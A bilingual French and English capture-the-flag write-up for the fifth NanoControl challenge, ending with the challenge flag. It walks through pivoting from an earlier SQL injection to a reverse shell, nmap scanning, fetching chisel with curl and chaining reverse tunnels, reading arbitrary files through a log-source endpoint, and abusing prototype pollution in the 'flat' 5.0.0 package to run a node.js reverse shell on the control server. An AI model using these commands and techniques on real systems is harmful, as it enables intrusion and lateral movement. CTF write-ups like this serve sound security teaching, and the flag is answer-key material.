# NanoControl - Control Server (5/7)

## Solution (FR)

La description mentionne que le serveur d'application et celui de controle sont dans le même réseau. Il faudrait donc faire de l'exploration réseau pour trouver le serveur de controle. Pour faire ça, il nous faut plus de libertée que ce que notre sqli nous offre. On peut donc utiliser notre sqli pour obtenir un reverse shell sur le serveur d'application.

On peut commencer par trouver quel binaires sont disponnibles dans `/usr/bin`. On trouve que netcat est présent, ce qui nous simplifie grandement la tâche. Personnellement, j'ai pas réussi à directement avoir mon revshell en appellant netcat, mais en créant un petit script qui fait mon reverse shell, ça fonctionne. On peut donc réutiliser notre solve script précédent pour faire ça.

[Solve script](rev_shell_app_server.py)

Une fois qu'on as un reverse shell, on peut executer des commandes avec beaucoup moins de restrictions. On peut donc commencer à explorer la machine. La description mentionne que le serveur d'application et celui de controle sont dans le même réseau. C'est un bon indice pour trouver quoi faire. La première étape est donc de faire un peu de reconaissance sur le réseau.

```bash
ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host
       valid_lft forever preferred_lft forever
2: eth0@if179: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default
    link/ether 46:4c:1b:a3:46:e1 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 192.168.32.2/20 brd 192.168.47.255 scope global eth0
       valid_lft forever preferred_lft forever
3: eth1@if183: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default
    link/ether 36:30:1f:82:fb:17 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 172.28.0.2/16 brd 172.28.255.255 scope global eth1
       valid_lft forever preferred_lft forever
4: eth2@if186: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default
    link/ether aa:7e:2a:1d:2f:e0 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 172.29.0.3/16 brd 172.29.255.255 scope global eth2
       valid_lft forever preferred_lft forever
```

On remarque 3 ports ethernet, qui devraient être en théorie le application client, le shellctf (simulé ici avec un container ubuntu) et le serveur de controle. On peut donc utiliser nmap pour scanner les ips et trouver le serveur de controle.

```bash
nmap -sn 172.29.0.0/16
Starting Nmap 7.93 ( https://nmap.org ) at 2026-06-26 05:15 UTC
Nmap scan report for 172.29.0.1
Host is up (0.00030s latency).
Nmap scan report for nanocontrol-2-control_server-1.nanocontrol-2_net_m5_m6 (172.29.0.3)
```
Sur 172.29.0.0/16 on trouve l'IP du serveur de controle (172.29.0.3)
En lancant un nmap pour trouver les services ouverts sur le serveur de controle, on tombe sur ça:
```bash
nmap -sV 172.29.0.3
Starting Nmap 7.93 ( https://nmap.org ) at 2026-06-26 05:20 UTC
Nmap scan report for nanocontrol-2-control_server-1.nanocontrol-2_net_m5_m6 (172.29.0.3)
Host is up (0.000051s latency).
Not shown: 999 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
80/tcp open  http    Node.js Express framework

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 6.24 seconds
```

Great, on as un serveur web. On peut faire un tunnel chisel entre le shellctf et le application server, puis ensuite entre le shellCTF et notre host.

Si on fait un schema rapide, ça donne ça:

```
Host -> ShellCTF -> Application Server (revshell) -> Control Server(Port 80 ouvert)
```

Pour faire ça, on as quelques étapes a suivre.
Premièrement, il faut avoir l'executable de chisel dans notre application server. Pour ça, on peut juste utiliser un serveur web sur notre shellCTF qui va distribuer le fichier. Avec notre reverse shell, on peut ensuite appeller `curl 192.168.32.5:8000/ > chisel` pour le télécharger. Ensuite, on peut le rendre exécutable avec `chmod +x chisel`.

On peut ensuite lancer un premier serveur chisel, sur notre host: `chisel server -p 9999 --reverse`

Ensuite, on peut lancer le prochain serveur avec `chisel server -p 9292 --reverse` sur le shellctf.

Next, on doit lancer les clients. Il faut le faire sur notre shellCTF et notre application server, afin de faire quelque chose comme ça:
```
Host: Serveur
ShellCTF:
    - Serveur
    - Client qui se connecte au host et qui tunnel le serveur chisel
Application Server: Client qui se connect au ShellCTF chisel server et qui tunnel le Control Server port 80
```

Le premier client est celui du shellCTF: `chisel client 172.30.0.1:9999 R:9191:127.0.0.1:9898`
Donc on se connecte au host, et on tunnel le port 9898 du shellCTF au port 9191 du host.

Next, le client du application server: `./chisel client 192.168.32.3:9292 R:9898:172.29.0.3:80`
Celui la se connecte au shellCTF et tunnel le port 80 du control server au port 9898 du shellCTF.

On as donc localhost:9191 <- shellctf:9898 <- application_server:80, ce qui nous permet d'accéder au control server depuis notre host.

On tombe sur cette page web quand on se connecte au control server:

![page](imgs/image.png)

Un superuser token est demandé, on peut donc utiliser le token qu'on a trouvé dans le level 3 pour se connecter.

On arrive sur ce dashboard lorsqu'on est connecté.

![home](imgs/image-1.png)

Rien de bien interessant en soit, mais si on va sur le endpoint /docs (mentionné dans un #TODO dans le code source du Application Server), on retrouve l'API du control server.

![api](imgs/image-2.png)

Un des endpoints interessants est `POST /api/logs/sources`.

![postsources](imgs/image-3.png)

On remarque ici qu'on peut ajouter un directory comme source de logs. Il faut juste passer un directory et un file extension. Si on test avec "." comme directory et "ts" comme extension:
```json
{
  "name": "TEST2",
  "description": "TEST2",
  "directory_path": ".",
  "file_extension": ".ts"
}
```
Dans le dashboard, on as un nouvel onglet:

![test2logs](imgs/image-4.png)

Et on remarque qu'on as le contenu du fichier index.ts!

On peut donc utiliser cette fonction pour leak le code source du control server. En utilisant les imports pour se promener dans les directories, on trouve tout les controllers et routers, mais toujours pas de flag.

Si on continue notre exploration, vers le config_controller, on trouve des fonctions interessantes qui sont appellées par notre API.

La première est `set_config` qui contient ce morceau de code interessant:

```ts
    let script_execution_output = "";
    if (
      config["run_pre_execution_script"] &&
      config["run_pre_execution_script"] === true
    ) {
      const result = await this.run_pre_execution_script(config);
      if (!result.success) {
        return {
          success: false,
          error: `Pre-execution script failed: ${result.error}`,
        };
      }

      if (result.data) {
        script_execution_output = result.data;
      }
    }
```

Si notre config a "run_pre_execution_script" à true, on va call `run_pre_execution_script`:

```ts
  private async run_pre_execution_script(
    config: any,
  ): Promise<Response<string>> {
    let pre_exec_script = config["pre_execution_script"];
    if (!pre_exec_script) {
      return {
        success: false,
        error: "Missing pre_execution_script in config",
      };
    }
    if (!pre_exec_script["flags"]) {
      return {
        success: false,
        error: "Missing flags in pre_execution_script",
      };
    }
    if (
      !this.get_flag_value(
        pre_exec_script["flags"],
        RUN_ON_CONTROLER_MACHINE_FLAG,
      )
    ) {
      return {
        success: true,
        data: "Pre-execution script is set to run on target machine, skipping execution on controller",
      };
    }
    if (!pre_exec_script["type"]) {
      pre_exec_script["type"] = "js";
    }

    if (this.get_flag_value(pre_exec_script["flags"], INTERNAL_FUNCTION_FLAG)) {
      return this.execute_internal_function(pre_exec_script);
    } else {
      return await this.execute_external_script(pre_exec_script);
    }
  }
```

Si on veut obtenir le controle de la machine, on peut le faire en ouvrant un reverse shell sur shellCTF avec un pre_execution_script.

Petit bloquant, `set_config` se fait appeller par `PUT /api/config/machine/{machine_id}`, et on ne peut pas passer de pre_execution_script, ni de run_pre_execution_script comme paramètres. On remarque cependant que notre endpoint construit notre config. On peut garder ça pour un peu plus tard et passer à la prochain fonction interessante.

On a l'option d'ajouter une machine avec `POST /api/config/machine`. Il y as 2 choses qui devraient sauter aux yeux.

```ts
    let config: any = unflatten(machine_config);
```
```ts
    config.run_pre_execution_script = false;
    config.pre_execution_script = undefined;
```

Pour ceux qui ont un peu d'expérience avec les prototype pollution, unflatten devrait quand même vous faire tilt. On peut extraire le package.json avec notre endpoint de logs pour voir la version du package `flat` utilisé, et on voit qu'on est sur la version 5.0.0, qui est vulnérable au prototype pollution.

Même si notre `run_pre_execution_script` est forcé à false et que `pre_execution_script` est forcé à undefined, on peut combiner le prototype pollution dans `add_machines` avec la config construite dans `set_config` pour forcer `run_pre_execution_script` à true et `pre_execution_script` à notre script de reverse shell.

Il ne reste qu'a jouer avec les flags pour faire en sorte qu'on execute notre script de la façon qu'on veut. On peut donc se faire un petit script python pour faire nos requêtes et obtenir un reverse shell avec node.js vers notre shellCTF.

[Solve script final](rev_shell_control_server.py)

Une fois que notre reverse shell est ouvert, dans `/home/app` on trouve flag.txt, qui contient le flag du challenge.

## Solution (EN)

The description mentions that the application server and the control server are on the same network. We therefore need to do some network exploration to find the control server. To do that, we need more freedom than what our SQLi gives us. We can use our SQLi to get a reverse shell on the application server.

We can start by finding which binaries are available in `/usr/bin`. We find that netcat is present, which makes things much easier. Personally, I could not get my reverse shell directly by calling netcat, but creating a small script that opens my reverse shell works. We can therefore reuse our previous solve script to do this.

[Solve script](rev_shell_app_server.py)

Once we have a reverse shell, we can execute commands with far fewer restrictions. We can therefore start exploring the machine. The description mentions that the application server and the control server are on the same network. This is a good hint for figuring out what to do. The first step is therefore to do some network reconnaissance.

```bash
ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host
       valid_lft forever preferred_lft forever
2: eth0@if179: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default
    link/ether 46:4c:1b:a3:46:e1 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 192.168.32.2/20 brd 192.168.47.255 scope global eth0
       valid_lft forever preferred_lft forever
3: eth1@if183: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default
    link/ether 36:30:1f:82:fb:17 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 172.28.0.2/16 brd 172.28.255.255 scope global eth1
       valid_lft forever preferred_lft forever
4: eth2@if186: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default
    link/ether aa:7e:2a:1d:2f:e0 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 172.29.0.3/16 brd 172.29.255.255 scope global eth2
       valid_lft forever preferred_lft forever
```

We notice 3 Ethernet ports, which should theoretically be the application client, shellctf (simulated here with an Ubuntu container), and the control server. We can therefore use nmap to scan the IPs and find the control server.

```bash
nmap -sn 172.29.0.0/16
Starting Nmap 7.93 ( https://nmap.org ) at 2026-06-26 05:15 UTC
Nmap scan report for 172.29.0.1
Host is up (0.00030s latency).
Nmap scan report for nanocontrol-2-control_server-1.nanocontrol-2_net_m5_m6 (172.29.0.3)
```
On 172.29.0.0/16, we find the IP of the control server (172.29.0.3).
By running nmap to find open services on the control server, we find this:
```bash
nmap -sV 172.29.0.3
Starting Nmap 7.93 ( https://nmap.org ) at 2026-06-26 05:20 UTC
Nmap scan report for nanocontrol-2-control_server-1.nanocontrol-2_net_m5_m6 (172.29.0.3)
Host is up (0.000051s latency).
Not shown: 999 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
80/tcp open  http    Node.js Express framework

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 6.24 seconds
```

Great, we have a web server. We can make a chisel tunnel between shellctf and the application server, then between shellCTF and our host.

If we make a quick diagram, it looks like this:

```
Host -> ShellCTF -> Application Server (revshell) -> Control Server(Port 80 open)
```

To do this, we have a few steps to follow.
First, we need to have the chisel executable on our application server. To do that, we can just use a web server on our shellCTF that will serve the file. With our reverse shell, we can then call `curl 192.168.32.5:8000/ > chisel` to download it. Then we can make it executable with `chmod +x chisel`.

We can then start a first chisel server on our host: `chisel server -p 9999 --reverse`

Then we can start the next server with `chisel server -p 9292 --reverse` on shellctf.

Next, we need to start the clients. We need to do it on our shellCTF and our application server, in order to do something like this:
```
Host: Server
ShellCTF:
    - Server
    - Client that connects to the host and tunnels the chisel server
Application Server: Client that connects to the ShellCTF chisel server and tunnels the Control Server port 80
```

The first client is the one on shellCTF: `chisel client 172.30.0.1:9999 R:9191:127.0.0.1:9898`
So we connect to the host, and we tunnel port 9898 of shellCTF to port 9191 of the host.

Next, the application server client: `./chisel client 192.168.32.3:9292 R:9898:172.29.0.3:80`
This one connects to shellCTF and tunnels port 80 of the control server to port 9898 of shellCTF.

We therefore have localhost:9191 <- shellctf:9898 <- application_server:80, which lets us access the control server from our host.

We land on this web page when we connect to the control server:

![page](imgs/image.png)

A superuser token is requested, so we can use the token we found in level 3 to log in.

We arrive on this dashboard once we are logged in.

![home](imgs/image-1.png)

Nothing very interesting by itself, but if we go to the /docs endpoint (mentioned in a #TODO in the Application Server source code), we find the control server API.

![api](imgs/image-2.png)

One of the interesting endpoints is `POST /api/logs/sources`.

![postsources](imgs/image-3.png)

We notice here that we can add a directory as a log source. We only need to pass a directory and a file extension. If we test with "." as the directory and "ts" as the extension:
```json
{
  "name": "TEST2",
  "description": "TEST2",
  "directory_path": ".",
  "file_extension": ".ts"
}
```
In the dashboard, we have a new tab:

![test2logs](imgs/image-4.png)

And we notice that we have the contents of the index.ts file!

We can therefore use this function to leak the control server source code. By using the imports to move around the directories, we find all the controllers and routers, but still no flag.

If we continue our exploration toward the config_controller, we find interesting functions that are called by our API.

The first is `set_config`, which contains this interesting code:

```ts
    let script_execution_output = "";
    if (
      config["run_pre_execution_script"] &&
      config["run_pre_execution_script"] === true
    ) {
      const result = await this.run_pre_execution_script(config);
      if (!result.success) {
        return {
          success: false,
          error: `Pre-execution script failed: ${result.error}`,
        };
      }

      if (result.data) {
        script_execution_output = result.data;
      }
    }
```

If our config has "run_pre_execution_script" set to true, it will call `run_pre_execution_script`:

```ts
  private async run_pre_execution_script(
    config: any,
  ): Promise<Response<string>> {
    let pre_exec_script = config["pre_execution_script"];
    if (!pre_exec_script) {
      return {
        success: false,
        error: "Missing pre_execution_script in config",
      };
    }
    if (!pre_exec_script["flags"]) {
      return {
        success: false,
        error: "Missing flags in pre_execution_script",
      };
    }
    if (
      !this.get_flag_value(
        pre_exec_script["flags"],
        RUN_ON_CONTROLER_MACHINE_FLAG,
      )
    ) {
      return {
        success: true,
        data: "Pre-execution script is set to run on target machine, skipping execution on controller",
      };
    }
    if (!pre_exec_script["type"]) {
      pre_exec_script["type"] = "js";
    }

    if (this.get_flag_value(pre_exec_script["flags"], INTERNAL_FUNCTION_FLAG)) {
      return this.execute_internal_function(pre_exec_script);
    } else {
      return await this.execute_external_script(pre_exec_script);
    }
  }
```

If we want to take control of the machine, we can do it by opening a reverse shell to shellCTF with a pre_execution_script.

Small blocker: `set_config` is called by `PUT /api/config/machine/{machine_id}`, and we cannot pass pre_execution_script or run_pre_execution_script as parameters. However, we notice that our endpoint builds our config. We can keep that in mind for a little later and move on to the next interesting function.

We have the option to add a machine with `POST /api/config/machine`. There are 2 things that should stand out.

```ts
    let config: any = unflatten(machine_config);
```
```ts
    config.run_pre_execution_script = false;
    config.pre_execution_script = undefined;
```

For those with some prototype pollution experience, unflatten should still ring a bell. We can extract the package.json with our logs endpoint to see the version of the `flat` package being used, and we see that it is version 5.0.0, which is vulnerable to prototype pollution.

Even if our `run_pre_execution_script` is forced to false and `pre_execution_script` is forced to undefined, we can combine prototype pollution in `add_machines` with the config built in `set_config` to force `run_pre_execution_script` to true and `pre_execution_script` to our reverse shell script.

All that remains is to play with the flags to make sure our script executes the way we want. We can therefore make a small Python script to send our requests and obtain a node.js reverse shell to our shellCTF.

[Final solve script](rev_shell_control_server.py)

Once our reverse shell is open, in `/home/app` we find flag.txt, which contains the challenge flag.

## Flag

`DCI{5-9642e544-adce-49dc-92f5-f0194f854a30}`
